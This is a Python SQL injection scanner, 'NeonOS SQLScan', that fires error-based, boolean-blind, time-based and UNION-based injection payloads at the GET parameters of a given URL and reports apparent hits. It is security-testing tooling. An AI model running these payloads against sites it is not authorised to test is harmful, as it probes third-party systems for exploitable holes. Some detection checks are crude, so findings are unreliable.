#!/usr/bin/env python3
"""
NeonOS WebProbe - SQL Injection Scanner
Detects: Error-based, Boolean-blind, Time-based blind, UNION-based SQLi
"""

import requests
import argparse
import time
import sys
import json
import re
import urllib.parse
from concurrent.futures import ThreadPoolExecutor
from typing import List, Dict, Optional
from datetime import datetime

VERSION = "1.4.0"
BANNER = f"""
\033[38;5;196m ███████╗ ██████╗ ██╗     ██╗    ███████╗ ██████╗ █████╗ ███╗  ██╗
\033[38;5;202m ██╔════╝██╔═══██╗██║     ██║    ██╔════╝██╔════╝██╔══██╗████╗ ██║
\033[38;5;208m ███████╗██║   ██║██║     ██║    ███████╗██║     ███████║██╔██╗██║
\033[38;5;214m ╚════██║██║▄▄ ██║██║     ██║    ╚════██║██║     ██╔══██║██║╚████║
\033[38;5;220m ███████║╚██████╔╝███████╗██║    ███████║╚██████╗██║  ██║██║ ╚███║
\033[38;5;226m ╚══════╝ ╚══▀▀═╝ ╚══════╝╚═╝    ╚══════╝ ╚═════╝╚═╝  ╚═╝╚═╝  ╚══╝\033[0m
\033[38;5;244m                    NeonOS SQLScan v{VERSION} | SQL Injection Hunter\033[0m
"""

# Error signatures for different DBs
DB_ERRORS = {
    "MySQL":      [r"you have an error in your sql syntax",
                   r"warning: mysql_", r"unclosed quotation mark",
                   r"mysql_num_rows()", r"supplied argument is not a valid mysql"],
    "PostgreSQL": [r"pg_query\(\):", r"pg_exec\(\):", r"postgresql.*error",
                   r"warning.*pg_", r"valid postgresql result"],
    "MSSQL":      [r"microsoft ole db provider for sql server",
                   r"odbc sql server driver", r"sqlserver jdbc driver",
                   r"unclosed quotation mark after the character string"],
    "Oracle":     [r"ora-\d{5}", r"oracle error", r"oracle.*driver",
                   r"quoted string not properly terminated"],
    "SQLite":     [r"sqlite_error", r"sqlite3::query", r"unable to open database"],
}

# Payloads
PAYLOADS_ERROR = [
    "'", "''", "`", "``", ",", '"', '\\', '//', "/*", "*/",
    "'--", "'/*", "' OR '1'='1", "' OR 1=1--", "') OR ('1'='1",
    "1' AND 1=1--", "1' AND 1=2--", "' OR 'x'='x",
]

PAYLOADS_BOOLEAN = [
    ("' AND 1=1--",  "' AND 1=2--"),
    ("' OR 1=1--",   "' OR 1=2--"),
    ("1 AND 1=1",    "1 AND 1=2"),
    ("' AND 'a'='a", "' AND 'a'='b"),
]

PAYLOADS_TIME = [
    "'; WAITFOR DELAY '0:0:5'--",           # MSSQL
    "'; SELECT SLEEP(5)--",                  # MySQL
    "'; SELECT pg_sleep(5)--",               # PostgreSQL
    "' OR SLEEP(5)--",
    "1; WAITFOR DELAY '0:0:5'--",
    "' AND SLEEP(5) AND '1'='1",
]

PAYLOADS_UNION = [
    "' UNION SELECT NULL--",
    "' UNION SELECT NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL--",
    "' UNION ALL SELECT NULL--",
    "1 UNION SELECT 1,2,3--",
    "1 UNION ALL SELECT 1,2,3,4--",
]

class Finding:
    def __init__(self, url, param, payload, vuln_type, db_type="Unknown", confidence="Medium"):
        self.url        = url
        self.param      = param
        self.payload    = payload
        self.vuln_type  = vuln_type
        self.db_type    = db_type
        self.confidence = confidence
        self.timestamp  = datetime.now().isoformat()

    def __str__(self):
        return (f"\033[38;5;196m[VULN]\033[0m {self.vuln_type} | "
                f"Param: \033[38;5;220m{self.param}\033[0m | "
                f"DB: \033[38;5;208m{self.db_type}\033[0m | "
                f"Conf: {self.confidence}")

class SQLScanner:
    def __init__(self, target: str, cookies: str = "", headers: Dict = {},
                 timeout: float = 10.0, delay: float = 0.0, threads: int = 10,
                 level: int = 2):
        self.target   = target
        self.session  = requests.Session()
        self.timeout  = timeout
        self.delay    = delay
        self.threads  = threads
        self.level    = level
        self.findings: List[Finding] = []

        self.session.headers.update({
            "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36",
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        })
        if cookies:
            self.session.headers["Cookie"] = cookies
        self.session.headers.update(headers)

    def _get(self, url: str, params: Dict) -> Optional[requests.Response]:
        try:
            time.sleep(self.delay)
            return self.session.get(url, params=params, timeout=self.timeout, allow_redirects=True)
        except Exception:
            return None

    def _detect_db(self, text: str) -> str:
        text_lower = text.lower()
        for db, patterns in DB_ERRORS.items():
            for pat in patterns:
                if re.search(pat, text_lower):
                    return db
        return "Unknown"

    def _check_error(self, url: str, param: str, baseline: str):
        for payload in PAYLOADS_ERROR:
            resp = self._get(url, {param: payload})
            if resp is None:
                continue
            text = resp.text.lower()
            db = self._detect_db(text)
            if db != "Unknown":
                self.findings.append(Finding(url, param, payload,
                    "Error-based SQLi", db, "High"))
                return True
        return False

    def _check_boolean(self, url: str, param: str, baseline_len: int):
        for true_p, false_p in PAYLOADS_BOOLEAN:
            r_true  = self._get(url, {param: true_p})
            r_false = self._get(url, {param: false_p})
            if r_true is None or r_false is None:
                continue
            diff = abs(len(r_true.text) - len(r_false.text))
            # Significant difference → boolean-blind
            if diff > 20 and len(r_true.text) != len(r_false.text):
                self.findings.append(Finding(url, param, true_p,
                    "Boolean-blind SQLi", "Unknown", "Medium"))
                return True
        return False

    def _check_time(self, url: str, param: str):
        if self.level < 3:
            return False
        for payload in PAYLOADS_TIME:
            t0 = time.time()
            self._get(url, {param: payload})
            elapsed = time.time() - t0
            if elapsed >= 4.5:
                self.findings.append(Finding(url, param, payload,
                    "Time-based blind SQLi", "Unknown", "Medium"))
                return True
        return False

    def _check_union(self, url: str, param: str):
        if self.level < 2:
            return False
        for payload in PAYLOADS_UNION:
            resp = self._get(url, {param: payload})
            if resp and ("null" in resp.text.lower() or
                         re.search(r'\b\d+,\d+,\d+\b', resp.text)):
                self.findings.append(Finding(url, param, payload,
                    "UNION-based SQLi", "Unknown", "High"))
                return True
        return False

    def scan_url(self, url: str):
        parsed = urllib.parse.urlparse(url)
        params = dict(urllib.parse.parse_qsl(parsed.query))
        if not params:
            print(f"\033[38;5;244m[~] No GET params found in {url}\033[0m")
            return

        base_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"
        baseline = self._get(base_url, params)
        baseline_len = len(baseline.text) if baseline else 0

        for param in params:
            print(f"\033[38;5;39m[*] Testing param: {param}\033[0m")
            found = False
            found |= self._check_error(base_url, param, baseline_len)
            if not found:
                found |= self._check_boolean(base_url, param, baseline_len)
            if not found:
                found |= self._check_union(base_url, param)
            if not found:
                self._check_time(base_url, param)

    def report(self):
        if not self.findings:
            print("\n\033[38;5;82m[✓] No SQL injection found\033[0m")
            return
        print(f"\n\033[38;5;196m{'═'*60}")
        print(f"  FINDINGS: {len(self.findings)} vulnerability(ies) detected")
        print(f"{'═'*60}\033[0m")
        for f in self.findings:
            print(f)
        return [vars(f) for f in self.findings]

def main():
    print(BANNER)
    ap = argparse.ArgumentParser(description="NeonOS SQL Injection Scanner")
    ap.add_argument("url",              help="Target URL with params (e.g. http://site.com/page?id=1)")
    ap.add_argument("-c", "--cookies",  default="", help="Cookies string")
    ap.add_argument("-t", "--timeout",  type=float, default=10.0)
    ap.add_argument("-d", "--delay",    type=float, default=0.0, help="Delay between requests")
    ap.add_argument("--level",          type=int, default=2, help="Scan level 1-3 (3=time-based)")
    ap.add_argument("-o", "--output",   help="Save JSON report")
    args = ap.parse_args()

    scanner = SQLScanner(args.url, args.cookies, {}, args.timeout, args.delay, level=args.level)
    print(f"\033[38;5;39m[*] Target : {args.url}\033[0m")
    print(f"\033[38;5;39m[*] Level  : {args.level}\033[0m\n")
    scanner.scan_url(args.url)
    results = scanner.report()

    if args.output and results:
        with open(args.output, "w") as f:
            json.dump(results, f, indent=2)
        print(f"\n\033[38;5;82m[✓] Report saved → {args.output}\033[0m")

if __name__ == "__main__":
    main()
